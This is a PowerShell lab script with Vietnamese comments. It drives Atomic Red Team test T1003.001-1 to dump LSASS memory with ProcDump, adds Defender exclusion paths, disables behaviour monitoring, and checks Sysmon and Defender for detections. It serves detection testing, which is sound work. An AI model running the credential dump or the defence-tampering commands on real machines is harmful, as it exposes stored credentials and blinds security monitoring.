# KB11: dump bo nho LSASS bang bai Atomic T1003.001-1 (ProcDump), hai luot Defender bat / loai tru.
#   atomic_kb11.ps1 list                    danh sach bai T1003.001
#   atomic_kb11.ps1 eid10                   Sysmon EID 10 toi lsass gan nhat (chuan bi 1)
#   atomic_kb11.ps1 prereq                  tai procdump.exe (Invoke-AtomicTest -GetPrereqs)
#   atomic_kb11.ps1 run <file dump>         in T0 roi chay bai 1 voi output_file = <file dump>
#   atomic_kb11.ps1 threat                  Get-MpThreat / Get-MpThreatDetection 2 gio qua
#   atomic_kb11.ps1 exclude <thu muc>       Add-MpPreference -ExclusionPath, in lai danh sach
#   atomic_kb11.ps1 unexclude <thu muc>     Remove-MpPreference -ExclusionPath, in lai danh sach
#   atomic_kb11.ps1 bmoff                   Set-MpPreference -DisableBehaviorMonitoring $true (gia lap AV bi qua mat)
#   atomic_kb11.ps1 bmon                    bat lai behavior monitoring, in trang thai
#   atomic_kb11.ps1 dump <file dump>        Test-Path, kich thuoc, 4 byte dau (MDMP hay khong)
#   atomic_kb11.ps1 cleanup <file dump>     -Cleanup bai 1 roi xoa file
# Bai 1 chay procdump.exe -ma lsass.exe: mo handle lsass voi PROCESS_ALL_ACCESS (0x1fffff), la mot
# trong bon mat na ma sysmon-modular ghi EID 10 (0x1010, 0x143A, 0x1FFFFF, 0x1F1FFF).
param([string]$Action = 'list', [string]$Arg = '')
$ErrorActionPreference = 'Continue'
$psd1 = 'C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1'
$tech = 'T1003.001'
$num  = 1

function Show-Exclusions { '--- ExclusionPath'; (Get-MpPreference).ExclusionPath }
function Show-Dump([string]$f) {
    if (-not $f) { throw 'Thieu duong dan file dump' }
    "file=$f"
    if (Test-Path $f) {
        $i = Get-Item $f
        "ton tai=True kich thuoc=$($i.Length) byte ghi luc=$($i.LastWriteTimeUtc.ToString('o'))"
        $b = Get-Content $f -Encoding Byte -TotalCount 4
        "4 byte dau=$([System.Text.Encoding]::ASCII.GetString($b)) ($($b -join ','))"
    } else { 'ton tai=False' }
}

switch ($Action) {
    'list'  { Import-Module $psd1 -Force; Invoke-AtomicTest $tech -ShowDetailsBrief }
    'eid10' {
        $ev = Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -MaxEvents 1000
        "--- so su kien EID 10 trong 1000 su kien Sysmon gan nhat: $(($ev | Where-Object Id -eq 10 | Measure-Object).Count)"
        '--- 5 su kien EID 10 co chu lsass'
        $ev | Where-Object { $_.Id -eq 10 -and $_.Message -match 'lsass' } | Select-Object -First 5 TimeCreated,
            @{n='Msg';e={($_.Message -split "`n" | Select-String 'SourceImage:|GrantedAccess:') -join ' '}} | Format-List
        '--- 5 su kien EID 11 (tao file) co chu dmp'
        $ev | Where-Object { $_.Id -eq 11 -and $_.Message -match '\.dmp' } | Select-Object -First 5 TimeCreated,
            @{n='Msg';e={($_.Message -split "`n" | Select-String 'Image:|TargetFilename:') -join ' '}} | Format-List
    }
    'prereq' {
        Import-Module $psd1 -Force
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
        Invoke-AtomicTest $tech -TestNumbers $num -GetPrereqs
        Invoke-AtomicTest $tech -TestNumbers $num -CheckPrereqs
        $pd = 'C:\AtomicRedTeam\ExternalPayloads\procdump.exe'
        if (Test-Path $pd) { "procdump.exe: $((Get-Item $pd).Length) byte" } else { 'KHONG co procdump.exe' }
        Show-Exclusions
    }
    'run' {
        if (-not $Arg) { throw 'Thieu duong dan file dump' }
        New-Item -ItemType Directory (Split-Path $Arg) -Force | Out-Null
        Remove-Item $Arg -ErrorAction SilentlyContinue
        Import-Module $psd1 -Force
        "T0=$([DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds() / 1000)"
        "output_file=$Arg"
        Invoke-AtomicTest $tech -TestNumbers $num -InputArgs @{ output_file = $Arg }
        Start-Sleep 5
        '--- ket qua tren dia'
        Show-Dump $Arg
    }
    'threat' {
        '--- Get-MpThreat (ten moi de doa Defender gan)'
        Get-MpThreat -ErrorAction SilentlyContinue | Select-Object -First 5 ThreatName, SeverityID,
            @{n='Time';e={$_.InitialDetectionTime}}, @{n='Action';e={$_.ThreatStatusID}} | Format-List
        '--- Get-MpThreatDetection 2 gio qua'
        Get-MpThreatDetection -ErrorAction SilentlyContinue |
            Where-Object { $_.InitialDetectionTime -gt (Get-Date).AddHours(-2) } |
            Select-Object -First 10 InitialDetectionTime, ThreatID, ActionSuccess, Resources | Format-List
    }
    'exclude'   { if (-not $Arg) { throw 'Thieu thu muc' }; New-Item -ItemType Directory $Arg -Force | Out-Null
                  Add-MpPreference -ExclusionPath $Arg; Show-Exclusions }
    'unexclude' { if (-not $Arg) { throw 'Thieu thu muc' }; Remove-MpPreference -ExclusionPath $Arg; Show-Exclusions }
    'bmoff'     { Set-MpPreference -DisableBehaviorMonitoring $true; Start-Sleep 3
                  "BehaviorMonitorEnabled = $((Get-MpComputerStatus).BehaviorMonitorEnabled) (mong doi False)"
                  "RealTimeProtectionEnabled = $((Get-MpComputerStatus).RealTimeProtectionEnabled) (van True)" }
    'bmon'      { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue
                  Set-MpPreference -DisableBehaviorMonitoring $false; Start-Sleep 3
                  "BehaviorMonitorEnabled = $((Get-MpComputerStatus).BehaviorMonitorEnabled) (mong doi True)"
                  "RealTimeProtectionEnabled = $((Get-MpComputerStatus).RealTimeProtectionEnabled)" }
    'dump'      { Show-Dump $Arg }
    'cleanup'   {
        Import-Module $psd1 -Force
        Invoke-AtomicTest $tech -TestNumbers $num -InputArgs @{ output_file = $Arg } -Cleanup
        Remove-Item $Arg -ErrorAction SilentlyContinue
        Show-Dump $Arg
        Show-Exclusions
    }
    default { "Action '$Action' khong co" }
}
